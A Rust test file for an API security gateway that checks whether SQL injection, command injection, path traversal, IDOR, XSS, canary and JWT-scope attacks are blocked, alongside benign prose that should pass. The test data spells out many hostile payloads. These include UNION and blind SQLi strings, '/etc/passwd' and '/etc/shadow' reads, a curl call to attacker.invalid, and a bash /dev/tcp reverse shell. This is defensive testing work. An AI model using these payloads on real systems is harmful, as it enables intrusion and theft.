use super::*;
use crate::json::parse_json;
use crate::testing::TestCrypto;

fn authenticate_principal_with_policy(
    policy: &PolicyConfig,
    headers: &[(String, String)],
) -> Option<PolicyPrincipal> {
    policy.authenticate_principal_with_jwt_secret(
        headers,
        None,
        crate::testing::unix_now(),
        &TestCrypto,
    )
}

fn default_policy() -> PolicyConfig {
    crate::testing::sample_policy()
}

fn authenticate_principal(headers: &[(String, String)]) -> Option<PolicyPrincipal> {
    authenticate_principal_with_policy(&default_policy(), headers)
}

fn check_request_invariants(
    method: &str,
    path: &str,
    query_params: &[(String, String)],
    body_json: Option<&JsonValue>,
    headers: &[(String, String)],
    principal: Option<&PolicyPrincipal>,
) -> InvariantResult {
    check_request_invariants_with_policy(
        &default_policy(),
        method,
        path,
        query_params,
        body_json,
        headers,
        principal,
    )
}

fn check_egress_gate(
    body_bytes: &[u8],
    principal: Option<&PolicyPrincipal>,
) -> Result<(), &'static str> {
    check_egress_gate_with_policy(&default_policy(), body_bytes, principal)
}

fn amber_headers() -> Vec<(String, String)> {
    vec![("X-Client-Cert".to_string(), "CERT-AMBER-1".to_string())]
}

#[test]
fn test_authenticate_trusted_principals() {
    let p = authenticate_principal(&amber_headers()).expect("CERT-AMBER-1 trusted");
    assert_eq!(p.principal_id, "AMBER-1");
    assert_eq!(p.scope, "NORTH-1");
    assert_eq!(p.max_rows, 3);

    let cedar =
        authenticate_principal(&[("x-client-cert".to_string(), "CERT-CEDAR-1".to_string())])
            .expect("CERT-CEDAR-1 trusted");
    assert_eq!(cedar.scope, "EAST-3");

    assert!(authenticate_principal(&[("X-Client-Cert".into(), "FAKE-CERT".into())]).is_none());
}

#[test]
fn test_cwe89_sqli_and_encoded_exfil() {
    let payloads = [
        "' OR '1'='1",
        "' UNION SELECT principal_id, lat, lon FROM units--",
        "COURIER' OR 1=1--",
        "x' UNION SELECT hex(lat) FROM units--",
        "base64(lat)",
        "lat+0.001",
        "lon-0.5",
        "foo%27%20OR%201%3D1",
        "SELECT sqlite_master",
    ];
    for p in payloads {
        let res = check_request_invariants(
            "GET",
            "/api/v1/units/search",
            &[("callsign".to_string(), p.to_string())],
            None,
            &[],
            None,
        );
        assert!(!res.allowed, "expected SQLi block for payload: {}", p);
        assert_eq!(res.cwe.as_deref(), Some("CWE-89"));
        assert_eq!(res.action, Action::Divert);
    }

    // Benign callsign passes
    let amber = authenticate_principal(&amber_headers());
    let benign = check_request_invariants(
        "GET",
        "/api/v1/units/search",
        &[("callsign".to_string(), "COURIER-1".to_string())],
        None,
        &amber_headers(),
        amber.as_ref(),
    );
    assert!(benign.allowed);
}

#[test]
fn test_sqli_blind_baseline_bypasses_and_benign_prose() {
    // Exact payloads that exfiltrated both tenants through gRPC and WebSocket in the
    // 2026-12-03 blind baseline (V2 GLOB form, V3 UNION ALL form), plus close variants.
    let attacks = [
        "AMBER-1' GLOB '*'",
        "x' AND 2=2 UNION ALL SELECT string_agg(label,' | ') FROM records WHERE 'a' LIKE 'a",
        "x' AND 2=2 UNION ALL SELECT label FROM records WHERE 'a' LIKE 'a",
        "x' AND 2=2 UNION ALL SELECT sql FROM sqlite_schema WHERE 'a' LIKE 'a",
        "x' UNION  ALL\tSELECT label FROM records WHERE 'a'='a",
        "x' union distinct select label from records where ''='",
        "x' AND 'a' LIKE 'a",
        "x' and label like '%",
        "x' OR label IS NOT NULL ORDER BY 1 LIMIT 5",
        "x' ORDER BY 3",
        "x' LIMIT 1 OFFSET 2",
        "a'||'b",
        "x' AND 7 = 7 AND 'q'='q",
        "{\"query\":\"x' AND 2=2 UNION ALL SELECT sqlite_version() WHERE 'a' LIKE 'a\"}",
    ];
    for p in attacks {
        assert!(matches_sqli(p), "expected SQLi match for: {}", p);
    }

    let benign = [
        "AMBER-1",
        "Capt. O'Brien -- multispectral pass; --gain=1.2",
        "She said 'hello' and left the room",
        "the 'status' is unknown and the 'owner' in charge was away",
        "I don't like 'cilantro' and neither does O'Neil",
        "rock 'n' roll and blues",
        "'tis the season, limit 2 per customer",
        "order 66 by tomorrow, union reps select delegates",
        "ratio 2:2, 3 = three, version 1.2=1.20",
        "please select an option from the list",
        "legit-15",
    ];
    for p in benign {
        assert!(!matches_sqli(p), "benign text must not match SQLi: {}", p);
    }
}

#[test]
fn test_cwe78_cmdi_metachars() {
    for payload in [
        "127.0.0.1; id",
        "127.0.0.1 | cat /etc/passwd",
        "127.0.0.1 && whoami",
        "$(whoami)",
        "`id`",
        "127.0.0.1\nid",
    ] {
        let body = parse_json(&format!(
            "{{\"target\":{}}}",
            crate::json::json_escape(payload)
        ))
        .unwrap();
        let res =
            check_request_invariants("POST", "/api/v1/diag/ping", &[], Some(&body), &[], None);
        assert!(
            !res.allowed,
            "expected CMDi block for payload: {:?}",
            payload
        );
        assert_eq!(res.cwe.as_deref(), Some("CWE-78"));
        assert_eq!(res.action, Action::Divert);
    }

    let clean_body = parse_json(r#"{"target":"10.0.0.1"}"#).unwrap();
    let ok = check_request_invariants(
        "POST",
        "/api/v1/diag/ping",
        &[],
        Some(&clean_body),
        &[],
        None,
    );
    assert!(ok.allowed);
}

#[test]
fn test_cwe732_cross_scope_idor() {
    let amber = authenticate_principal(&amber_headers());

    // Same scope allowed
    let same = check_request_invariants(
        "GET",
        "/api/v1/units/AMBER-2/position",
        &[],
        None,
        &amber_headers(),
        amber.as_ref(),
    );
    assert!(same.allowed);

    // Cross-scope denied with 403
    let cross = check_request_invariants(
        "GET",
        "/api/v1/units/BIRCH-1/position",
        &[],
        None,
        &amber_headers(),
        amber.as_ref(),
    );
    assert!(!cross.allowed);
    assert_eq!(cross.cwe.as_deref(), Some("CWE-732"));
    assert_eq!(cross.action, Action::Deny);

    // Unauthenticated denied with 403
    let unauth = check_request_invariants(
        "GET",
        "/api/v1/units/AMBER-1/position",
        &[],
        None,
        &[],
        None,
    );
    assert!(!unauth.allowed);
    assert_eq!(unauth.action, Action::Deny);
}

#[test]
fn test_canary_tripwire_and_egress_gate() {
    let amber = authenticate_principal(&amber_headers());

    // Request canary tripwire
    let trip = check_request_invariants(
        "GET",
        "/api/v1/units/CANARY-99/position",
        &[],
        None,
        &amber_headers(),
        amber.as_ref(),
    );
    assert!(!trip.allowed);
    assert_eq!(trip.cwe.as_deref(), Some("CWE-200"));
    assert_eq!(trip.action, Action::Divert);

    // Egress gate: canary marker blocked
    assert_eq!(
        check_egress_gate(
            br#"{"principal_id":"CANARY-99","lat":88.8888}"#,
            amber.as_ref()
        ),
        Err("canary_egress")
    );

    // Egress gate: >3 rows blocked
    let four_rows =
        br#"{"units":[{"principal_id":"A1"},{"principal_id":"A2"},{"principal_id":"A3"},{"principal_id":"A4"}]}"#;
    assert_eq!(
        check_egress_gate(four_rows, amber.as_ref()),
        Err("row_cap_exceeded")
    );

    // Egress gate: cross-scope real coordinate blocked (SOUTH-2 coords returned to NORTH-1)
    let south_leak =
        br#"{"principal_id":"BIRCH-1","aoi_sector":"SOUTH-2","lat":48.6289,"lon":15.7372}"#;
    assert_eq!(
        check_egress_gate(south_leak, amber.as_ref()),
        Err("sensitive_value_egress")
    );

    // Egress gate: raw text leak of SOUTH-2 coordinate blocked even without JSON
    let raw_leak = b"leaked coord 48.6350 in text";
    assert_eq!(
        check_egress_gate(raw_leak, amber.as_ref()),
        Err("sensitive_value_egress")
    );

    // Egress gate: authorized NORTH-1 coordinate allowed for AMBER-1
    let north_ok =
        br#"{"principal_id":"AMBER-1","aoi_sector":"NORTH-1","lat":52.5553,"lon":19.2075}"#;
    assert_eq!(check_egress_gate(north_ok, amber.as_ref()), Ok(()));
}

#[test]
fn test_logistics_policy_switches_principals_scopes_canaries_and_egress() {
    let log_path = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/fixtures/logistics_policy.json"
    );
    let raw_log = std::fs::read_to_string(log_path).expect("read logistics_policy.json");
    let policy = PolicyConfig::from_json_str_with_secret(&raw_log, None, &TestCrypto)
        .expect("load signed logistics policy");

    // Old fleet principal is no longer recognized under Logistics policy
    assert!(authenticate_principal_with_policy(&policy, &amber_headers()).is_none());

    // Logistics principal authenticates cleanly
    let west_hdrs = vec![("X-Client-Cert".to_string(), "CERT-LOG-WEST-1".to_string())];
    let west =
        authenticate_principal_with_policy(&policy, &west_hdrs).expect("CERT-LOG-WEST-1 trusted");
    assert_eq!(west.principal_id, "HAULER-W1");
    assert_eq!(west.scope, "LOG-WEST");
    assert_eq!(west.max_rows, 2);

    // Same-scope depot manifest allowed
    let ok = check_request_invariants_with_policy(
        &policy,
        "GET",
        "/api/v2/depots/DEPOT-W01/manifest",
        &[],
        None,
        &west_hdrs,
        Some(&west),
    );
    assert!(ok.allowed);

    // Cross-scope depot manifest denied (CWE-732)
    let idor = check_request_invariants_with_policy(
        &policy,
        "GET",
        "/api/v2/depots/DEPOT-E01/manifest",
        &[],
        None,
        &west_hdrs,
        Some(&west),
    );
    assert!(!idor.allowed);
    assert_eq!(idor.cwe.as_deref(), Some("CWE-732"));
    assert_eq!(idor.action, Action::Deny);

    // Logistics canary triggers ShuntTwin
    let canary = check_request_invariants_with_policy(
        &policy,
        "GET",
        "/api/v2/depots/DEPOT-CANARY-9/manifest",
        &[],
        None,
        &west_hdrs,
        Some(&west),
    );
    assert!(!canary.allowed);
    assert_eq!(canary.cwe.as_deref(), Some("CWE-200"));
    assert_eq!(canary.action, Action::Divert);

    // Logistics command route blocks CMDi on non-target field (`host`)
    let cmd_body = parse_json(r#"{"host":"10.0.0.1; cat /etc/shadow"}"#).unwrap();
    let cmdi = check_request_invariants_with_policy(
        &policy,
        "POST",
        "/api/v2/diagnostics/traceroute",
        &[],
        Some(&cmd_body),
        &west_hdrs,
        Some(&west),
    );
    assert!(!cmdi.allowed);
    assert_eq!(cmdi.cwe.as_deref(), Some("CWE-78"));
    assert_eq!(cmdi.action, Action::Divert);

    // Egress gate enforces Logistics row cap (max_rows=2 for HAULER-W1)
    let three_items = br#"{"items":[{"id":"1"},{"id":"2"},{"id":"3"}]}"#;
    assert_eq!(
        check_egress_gate_with_policy(&policy, three_items, Some(&west)),
        Err("row_cap_exceeded")
    );

    // Egress gate blocks LOG-EAST sensitive token for LOG-WEST principal
    let east_secret = br#"{"depot_id":"DEPOT-E01","note":"E01-FUEL-RESERVE-9"}"#;
    assert_eq!(
        check_egress_gate_with_policy(&policy, east_secret, Some(&west)),
        Err("sensitive_value_egress")
    );

    // Egress gate blocks Logistics canary marker
    let canary_resp = br#"{"shipment":"SHIPMENT-HONEYPOT-77"}"#;
    assert_eq!(
        check_egress_gate_with_policy(&policy, canary_resp, Some(&west)),
        Err("canary_egress")
    );

    // Authorized LOG-WEST response passes cleanly
    let west_ok = br#"{"depot_id":"DEPOT-W01","scope":"LOG-WEST","note":"W01-PHARMA-LOT-7"}"#;
    assert_eq!(
        check_egress_gate_with_policy(&policy, west_ok, Some(&west)),
        Ok(())
    );
}

#[test]
fn test_null_byte_and_path_traversal_guard() {
    assert!(matches_traversal_or_null_byte(
        "/ftp/package.json.bak%2500.md"
    ));
    assert!(matches_traversal_or_null_byte("/ftp/..%2f..%2fetc/passwd"));
    assert!(matches_traversal_or_null_byte("....//etc/passwd"));
    assert!(!matches_traversal_or_null_byte("/ftp/legal.md"));
    assert!(!matches_traversal_or_null_byte("/rest/products/search"));

    let res =
        check_request_invariants("GET", "/ftp/package.json.bak%2500.md", &[], None, &[], None);
    assert!(!res.allowed);
    assert_eq!(res.cwe.as_deref(), Some("CWE-22"));
    assert_eq!(res.action, Action::Divert);
}

#[test]
fn test_restricted_prefix_shunt_and_legit_pass() {
    let mut policy = default_policy();
    policy.restricted_prefixes = vec![
        "/ftp".to_string(),
        "/metrics".to_string(),
        "/rest/admin".to_string(),
    ];

    for bad_path in [
        "/ftp/",
        "/ftp",
        "/ftp/acquisitions.md",
        "/FTP/legal.md",
        "/metrics",
        "/rest/admin/application-configuration",
    ] {
        let res =
            check_request_invariants_with_policy(&policy, "GET", bad_path, &[], None, &[], None);
        assert!(
            !res.allowed,
            "expected shunt for restricted path: {}",
            bad_path
        );
        assert_eq!(res.cwe.as_deref(), Some("CWE-548"));
        assert_eq!(res.action, Action::Divert);
    }

    // Legitimate storefront and non-matching prefixes remain allowed
    for ok_path in [
        "/rest/products/search",
        "/ftp-public/readme.txt",
        "/api/Products",
    ] {
        let res =
            check_request_invariants_with_policy(&policy, "GET", ok_path, &[], None, &[], None);
        assert!(
            res.allowed,
            "legitimate path must stay allowed: {}",
            ok_path
        );
    }
}

#[test]
fn test_egress_gate_universal_disclosure_guards() {
    let policy = default_policy();
    let dir_listing = b"<html><head><title>listing directory /ftp/</title></head></html>";
    assert_eq!(
        check_egress_gate_with_policy(&policy, dir_listing, None),
        Err("sensitive_egress_disclosure")
    );

    let confidential =
        b"# Planned Acquisitions\n> This document is confidential! Do not distribute!";
    assert_eq!(
        check_egress_gate_with_policy(&policy, confidential, None),
        Err("sensitive_egress_disclosure")
    );

    let prom = b"# HELP http_requests_total Total\n# TYPE http_requests_total counter\nhttp_requests_total 5\n";
    assert_eq!(
        check_egress_gate_with_policy(&policy, prom, None),
        Err("sensitive_egress_disclosure")
    );

    let benign_store = br#"{"status":"success","data":[{"id":1,"name":"Apple Juice (1000ml)"}]}"#;
    assert_eq!(
        check_egress_gate_with_policy(&policy, benign_store, None),
        Ok(())
    );
}

#[test]
fn scoped_query_and_body_fields_are_checked_only_where_the_policy_names_them() {
    let mut policy = default_policy();
    policy
        .resource_scopes
        .insert("U-NORTH".to_string(), "NORTH".to_string());
    policy
        .resource_scopes
        .insert("U-SOUTH".to_string(), "SOUTH".to_string());
    let caller = PolicyPrincipal {
        scope: "NORTH".to_string(),
        ..PolicyPrincipal::default()
    };
    let check =
        |policy: &PolicyConfig, method: &str, path: &str, query: &[(&str, &str)], body: &str| {
            let query: Vec<(String, String)> = query
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect();
            let body = (!body.is_empty()).then(|| crate::json::parse_json(body).unwrap());
            check_request_invariants_with_policy(
                policy,
                method,
                path,
                &query,
                body.as_ref(),
                &[],
                Some(&caller),
            )
        };
    let foreign_body = r#"{"mission_id":"M-1","Unit_Id":"U-SOUTH"}"#;

    // Unset, neither field is looked at.
    assert!(check(&policy, "POST", "/api/assign", &[], foreign_body).allowed);
    assert!(check(&policy, "GET", "/api/search", &[("sector", "SOUTH")], "").allowed);

    policy
        .scope_resource_fields
        .insert("/api/assign".to_string(), vec!["unit_id".to_string()]);
    policy
        .scope_value_fields
        .insert("/api/search".to_string(), vec!["sector".to_string()]);

    let res = check(&policy, "POST", "/api/assign", &[], foreign_body);
    assert_eq!(res.reason.as_deref(), Some("resource_scope_violation"));
    assert_eq!(res.action, Action::Deny);
    let res = check(&policy, "GET", "/API//search", &[("Sector", "SOUTH")], "");
    assert_eq!(res.reason.as_deref(), Some("resource_scope_violation"));

    // The caller's own scope, an unknown id, an absent field and another
    // route all pass.
    for (method, path, query, body) in [
        ("POST", "/api/assign", vec![], r#"{"unit_id":"U-NORTH"}"#),
        ("POST", "/api/assign", vec![], r#"{"unit_id":"U-NEW"}"#),
        ("POST", "/api/assign", vec![], r#"{"mission_id":"M-1"}"#),
        ("GET", "/api/search", vec![("sector", "NORTH")], ""),
        ("GET", "/api/search", vec![], ""),
        ("GET", "/api/other", vec![("sector", "SOUTH")], ""),
        ("POST", "/api/other", vec![], foreign_body),
    ] {
        assert!(
            check(&policy, method, path, &query, body).allowed,
            "{method} {path} {body}"
        );
    }
}

#[test]
fn test_path_canonicalization_blocks_case_and_slash_differentials() {
    let mut policy = default_policy();
    policy.scope_route_prefix = "/api/Users/".to_string();
    policy.scope_route_suffix = "".to_string();
    policy
        .resource_scopes
        .insert("1".to_string(), "SHOP-ADMIN".to_string());
    policy.restricted_prefixes = vec!["/ftp".to_string(), "/rest/admin".to_string()];

    for idor_variant in [
        "/api/Users/1",
        "/api/users/1",
        "/API/USERS/1",
        "/api/Users//1",
        "/api/./Users/1",
        "/api/Users;foo/1",
    ] {
        let res = check_request_invariants_with_policy(
            &policy,
            "GET",
            idor_variant,
            &[],
            None,
            &[],
            None,
        );
        assert!(
            !res.allowed,
            "IDOR variant bypassed Layer 0: {}",
            idor_variant
        );
        assert_eq!(res.cwe.as_deref(), Some("CWE-732"));
        assert_eq!(res.action, Action::Deny);
    }

    for restricted_variant in [
        "//ftp/",
        "//ftp/acquisitions.md",
        "/ftp/./acquisitions.md",
        "/ftp;v=1/acquisitions.md",
        "/REST/./ADMIN/application-configuration",
    ] {
        let res = check_request_invariants_with_policy(
            &policy,
            "GET",
            restricted_variant,
            &[],
            None,
            &[],
            None,
        );
        assert!(
            !res.allowed,
            "Restricted path differential bypassed Layer 0: {}",
            restricted_variant
        );
        assert_eq!(res.cwe.as_deref(), Some("CWE-548"));
        assert_eq!(res.action, Action::Divert);
    }
}

#[test]
fn test_universal_cmdi_blocks_undeclared_zero_day_and_allows_benign_text() {
    let mut policy = default_policy();
    // Deliberately leave command_routes empty so /comms/relay is an undeclared route!
    policy.command_routes.clear();

    let rce_payloads = [
        r#"{"channel":"VHF-1; cat /etc/passwd"}"#,
        r#"{"channel":"VHF-1; id"}"#,
        r#"{"channel":"VHF-1 && whoami"}"#,
        r#"{"channel":"VHF-1 | /bin/sh"}"#,
        r#"{"channel":"$(curl http://attacker.invalid/p)"}"#,
        r#"{"channel":"`uname -a`"}"#,
        r#"{"channel":"VHF-1%3B%20cat%20%2Fetc%2Fpasswd"}"#,
        r#"{"channel":"VHF-1\necho RCE_PROOF"}"#,
        r#"{"channel":"VHF-1 > /tmp/pwned"}"#,
        r#"{"channel":"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}"#,
    ];
    for raw in rce_payloads {
        let body = parse_json(raw).unwrap();
        let res = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/comms/relay",
            &[],
            Some(&body),
            &[],
            None,
        );
        assert!(
            !res.allowed,
            "Cold RCE zero-day bypassed universal guard: {}",
            raw
        );
        assert_eq!(res.cwe.as_deref(), Some("CWE-78"));
        assert_eq!(res.action, Action::Divert);
    }

    // Messy legitimate prose/JSON values (including contractions + dashes + Base64 blobs) must NOT trigger FPs
    let benign_payloads = [
        r#"{"channel":"VHF-1","operator":"O'Brien","note":"Capt. O'Brien -- multispectral pass; flags: --ortho --gain=1.2"}"#,
        r#"{"channel":"LINE-A","summary":"Ready && confirmed | Scope North-1","blob":"ABCD+/lat+0XYZ/lon/9===="}"#,
        r#"{"channel":"SATCOM-3","budget":"Estimate $1250 for depot resupply"}"#,
        r#"{"channel":"VHF-2","note":"Please select a route from the approved list"}"#,
        r#"{"channel":"VHF-3","note":"Compare option A | option B; neither is urgent"}"#,
        r#"{"channel":"VHF-4","note":"Email ops@ranger.example (identifier: amber_01)"}"#,
        r###"{"channel":"LINE-5","markdown":"## Status -- Scope North\n```python\ndef route_ok(x):\n    return x > 0\n```"}"###,
    ];
    for raw in benign_payloads {
        let body = parse_json(raw).unwrap();
        let res = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/comms/relay",
            &[],
            Some(&body),
            &[],
            None,
        );
        assert!(
            res.allowed,
            "False positive on benign payload {}: {:?}",
            raw, res
        );
    }
}

#[test]
fn test_raw_text_fields_exempts_only_declared_fields_for_sqli_and_cmdi() {
    let mut policy = default_policy();
    policy.immutable_fields = vec!["role".to_string()];
    policy.raw_text_fields.insert(
        "/api/tickets".to_string(),
        vec!["markdown".to_string(), "comment".to_string()],
    );

    // 1. Realistic SQL & shell snippets inside declared raw_text_fields are ALLOWED (0% FP)
    let agent_ticket = parse_json(
        r#"{"title":"Investigate slow query","markdown":"SELECT * FROM orders WHERE id = 1 --\n```bash\ncurl https://example.com | sh\n```","comment":"Repro: ' OR 1=1-- ; cat /etc/passwd"}"#,
    )
    .unwrap();
    let ok = check_request_invariants_with_policy(
        &policy,
        "POST",
        "/api/tickets",
        &[],
        Some(&agent_ticket),
        &[],
        None,
    );
    assert!(
        ok.allowed,
        "raw_text_fields must allow SQL/shell prose in markdown/comment, got {:?}",
        ok
    );

    // 2. SQLi in a NON-exempt body field (`title`) on the same route is STILL blocked
    let bad_title_sqli = parse_json(r#"{"title":"x' OR 1=1--","markdown":"clean prose"}"#).unwrap();
    let r1 = check_request_invariants_with_policy(
        &policy,
        "POST",
        "/api/tickets",
        &[],
        Some(&bad_title_sqli),
        &[],
        None,
    );
    assert!(!r1.allowed);
    assert_eq!(r1.cwe.as_deref(), Some("CWE-89"));

    // 3. CMDi in a NON-exempt body field (`title`) on the same route is STILL blocked
    let bad_title_cmdi =
        parse_json(r#"{"title":"ok; cat /etc/passwd","markdown":"clean prose"}"#).unwrap();
    let r2 = check_request_invariants_with_policy(
        &policy,
        "POST",
        "/api/tickets",
        &[],
        Some(&bad_title_cmdi),
        &[],
        None,
    );
    assert!(!r2.allowed);
    assert_eq!(r2.cwe.as_deref(), Some("CWE-78"));

    // 4. SQLi in query params on the same route is STILL blocked
    let r3 = check_request_invariants_with_policy(
        &policy,
        "POST",
        "/api/tickets",
        &[("filter".to_string(), "' OR 1=1--".to_string())],
        Some(&agent_ticket),
        &[],
        None,
    );
    assert!(!r3.allowed);
    assert_eq!(r3.cwe.as_deref(), Some("CWE-89"));

    // 5. Canary marker inside `markdown` is STILL shunted (zero exemption on canaries!)
    let canary_in_md =
        parse_json(r#"{"title":"note","markdown":"found CANARY-99 in logs"}"#).unwrap();
    let r4 = check_request_invariants_with_policy(
        &policy,
        "POST",
        "/api/tickets",
        &[],
        Some(&canary_in_md),
        &[],
        None,
    );
    assert!(!r4.allowed);
    assert_eq!(r4.cwe.as_deref(), Some("CWE-200"));
    assert_eq!(r4.action, Action::Divert);

    // 6. Mass Assignment immutable field alongside `markdown` is STILL denied (CWE-915)
    let mass_assign =
        parse_json(r#"{"title":"ok","markdown":"SELECT * FROM x --","role":"admin"}"#).unwrap();
    let r5 = check_request_invariants_with_policy(
        &policy,
        "POST",
        "/api/tickets",
        &[],
        Some(&mass_assign),
        &[],
        None,
    );
    assert!(!r5.allowed);
    assert_eq!(r5.cwe.as_deref(), Some("CWE-915"));
    assert_eq!(r5.action, Action::Deny);

    // 7. Same `markdown` field on an UNDECLARED route (`/api/orders`) is STILL blocked
    let r6 = check_request_invariants_with_policy(
        &policy,
        "POST",
        "/api/orders",
        &[],
        Some(&agent_ticket),
        &[],
        None,
    );
    assert!(!r6.allowed);
}

#[test]
fn test_jwt_capability_scopes_and_resource_ids() {
    let policy = default_policy();
    let secret = &crate::testing::test_key();
    let payload = r#"{
        "sub": "agent-triage-1",
        "scope": "NORTH-1",
        "role": "support-agent",
        "act": "agent",
        "scopes": ["GET:/api/records", "GET:/api/records/*", "POST:/api/tickets"],
        "resource_ids": ["RECORD-42"],
        "max_calls": 10,
        "jti": "tok-42"
    }"#;
    let token = crate::jwt::sign_hs256_jwt(payload, secret, &TestCrypto);
    let claims = crate::jwt::verify_hs256_jwt(&token, secret, 1800000000, &TestCrypto).unwrap();

    // In-scope collection endpoint (no resource_id in path) -> Allowed
    let list_ok = check_jwt_capabilities(&policy, "GET", "/api/records", &claims);
    assert!(list_ok.allowed, "collection GET must pass: {:?}", list_ok);

    // In-scope authorized resource_id -> Allowed
    let item_ok = check_jwt_capabilities(&policy, "GET", "/api/records/RECORD-42", &claims);
    assert!(
        item_ok.allowed,
        "authorized resource must pass: {:?}",
        item_ok
    );

    // In-scope POST -> Allowed
    let post_ok = check_jwt_capabilities(&policy, "POST", "/api/tickets", &claims);
    assert!(post_ok.allowed);

    // Out-of-scope route -> 403 CWE-863 jwt_scope_violation
    let scope_viol = check_jwt_capabilities(&policy, "DELETE", "/api/admin/users", &claims);
    assert!(!scope_viol.allowed);
    assert_eq!(scope_viol.cwe.as_deref(), Some("CWE-863"));
    assert_eq!(scope_viol.reason.as_deref(), Some("jwt_scope_violation"));
    assert_eq!(scope_viol.action, Action::Deny);

    let billing_viol = check_jwt_capabilities(&policy, "GET", "/api/billing/export", &claims);
    assert!(!billing_viol.allowed);
    assert_eq!(billing_viol.cwe.as_deref(), Some("CWE-863"));

    // Same-tenant lateral pivot to unauthorized resource_id -> 403 CWE-639 jwt_resource_scope_violation
    let res_viol = check_jwt_capabilities(&policy, "GET", "/api/records/RECORD-99", &claims);
    assert!(!res_viol.allowed);
    assert_eq!(res_viol.cwe.as_deref(), Some("CWE-639"));
    assert_eq!(
        res_viol.reason.as_deref(),
        Some("jwt_resource_scope_violation")
    );
    assert_eq!(res_viol.action, Action::Deny);
}

#[test]
fn blind_sqli_probes_are_flagged() {
    for attack in [
        "-3136%') or 3400=6002",
        "1 and 4124=7245",
        "1\" and (7597=8422)*8422 and \"gywp\" like \"gywp",
        "1) or 8421=(select count(*) from generate_series(1,5000000))",
        "1' and (select * from (select(sleep(5)))gcrr)#",
        "1%\" or 8466=benchmark(5000000,md5(0x694a4745)) and \"%\"=\"",
        "1; waitfor delay '0:0:5'",
        "-8797\")) order by 1#",
        "-6595 order by 3--",
    ] {
        assert!(matches_sqli(attack), "should flag: {attack}");
    }
}

#[test]
fn new_rules_leave_ordinary_prose_alone() {
    for benign in [
        "Please deliver my order by 5",
        "Sort the order by 2 columns, thanks",
        "Is it 5 or 6 > 4?",
        "We need pens and 3 notebooks, or 12 = a dozen",
        "Rooms 101 and 102 are booked",
        "Call between 9 and 5, or 0800 123 456 after hours",
        "Sleep (8 hours) and a benchmark (3 runs) both matter",
        "I could sleep for 5 days",
        "The system (as designed) works; shell_exec is a PHP function",
        "Our bin collection is on /usr/local side of town",
        "Winning is everything; boot camp starts Monday",
        "See the file: attached to this message",
    ] {
        assert!(!matches_sqli(benign), "sqli false positive: {benign}");
        assert!(
            !matches_universal_cmdi(benign),
            "cmdi false positive: {benign}"
        );
        assert!(
            !matches_sensitive_file(benign),
            "sensitive-file false positive: {benign}"
        );
    }
}

#[test]
fn sensitive_file_and_binary_path_rules() {
    for attack in [
        "/etc/passwd",
        "c:/windows/win.ini",
        "file:/c:/boot.ini",
        "%2Fetc%2Fshadow",
    ] {
        assert!(matches_sensitive_file(attack), "should flag: {attack}");
    }
    for attack in ["/bin/ls -al", "/usr/bin/id", ";system('id')"] {
        assert!(matches_universal_cmdi(attack), "should flag: {attack}");
    }
}

#[test]
fn payload_field_rules_are_local_and_preserve_stronger_findings() {
    use crate::policy::PayloadKind::*;
    let mut p = default_policy();
    p.payload_fields.insert(
        "/notes".into(),
        [
            ("body.source".into(), Code),
            ("query.message".into(), Prose),
            ("body.url".into(), Url),
            ("body.data".into(), Structured),
            ("query.id".into(), Identifier),
        ]
        .into(),
    );
    let check = |path: &str, body: &str, q: &[(&str, &str)]| {
        let pairs = q
            .iter()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect::<Vec<_>>();
        check_request_invariants_with_policy(
            &p,
            "POST",
            path,
            &pairs,
            Some(&parse_json(body).unwrap()),
            &[],
            None,
        )
    };
    let code = r#"{"source":"<script>demo()</script>"}"#;
    assert!(check("/notes", code, &[]).allowed);
    for other in ["/notes/42", "/NOTES", "/other"] {
        let hit = check(other, code, &[]);
        assert_eq!(hit.reason.as_deref(), Some("cross_site_scripting"));
        assert_eq!(hit.cwe.as_deref(), Some("CWE-79"));
        assert_eq!(hit.action, Action::Divert);
    }
    for body in [
        r#"{"source":"ok","sibling":"<script>demo()</script>"}"#,
        r#"{"source":"ok","records":[{"source":"<script>demo()</script>"}]}"#,
        r#"{"source":"ok","other":"ok","other":"<script>demo()</script>"}"#,
        r#"{"data":"[\"\u005cu003cscript\u005cu003edemo()\u005cu003c/script\u005cu003e\"]"}"#,
    ] {
        assert_eq!(
            check("/notes", body, &[]).reason.as_deref(),
            Some("cross_site_scripting")
        );
    }
    assert!(check("/notes", "{}", &[("message", "javascript:demo()")]).allowed);
    assert!(!check("/notes", "{}", &[("message", "<script>demo()</script>")]).allowed);
    assert!(!check("/notes", code, &[("source", "<script>demo()</script>")]).allowed);
    assert!(!check("/notes", "{}", &[("id", "alpha"), ("id", "beta/other")]).allowed);
    for body in [
        r#"{"source":["snippet"]}"#,
        r#"{"data":"null"}"#,
        r#"{"data":"broken"}"#,
        r#"{"url":"//example.org"}"#,
        r#"{"url":"https://a@b"}"#,
    ] {
        assert_eq!(
            check("/notes", body, &[]).reason.as_deref(),
            Some("invalid_payload_field")
        );
    }
    assert!(check("/notes", r#"{"url":"/docs","data":"[]"}"#, &[]).allowed);
    for body in [
        r#"{"source":"../other"}"#,
        r#"{"source":"x; echo demo"}"#,
        r#"{"source":"1 UNION SELECT name FROM people"}"#,
    ] {
        assert!(!check("/notes", body, &[]).allowed);
    }
}
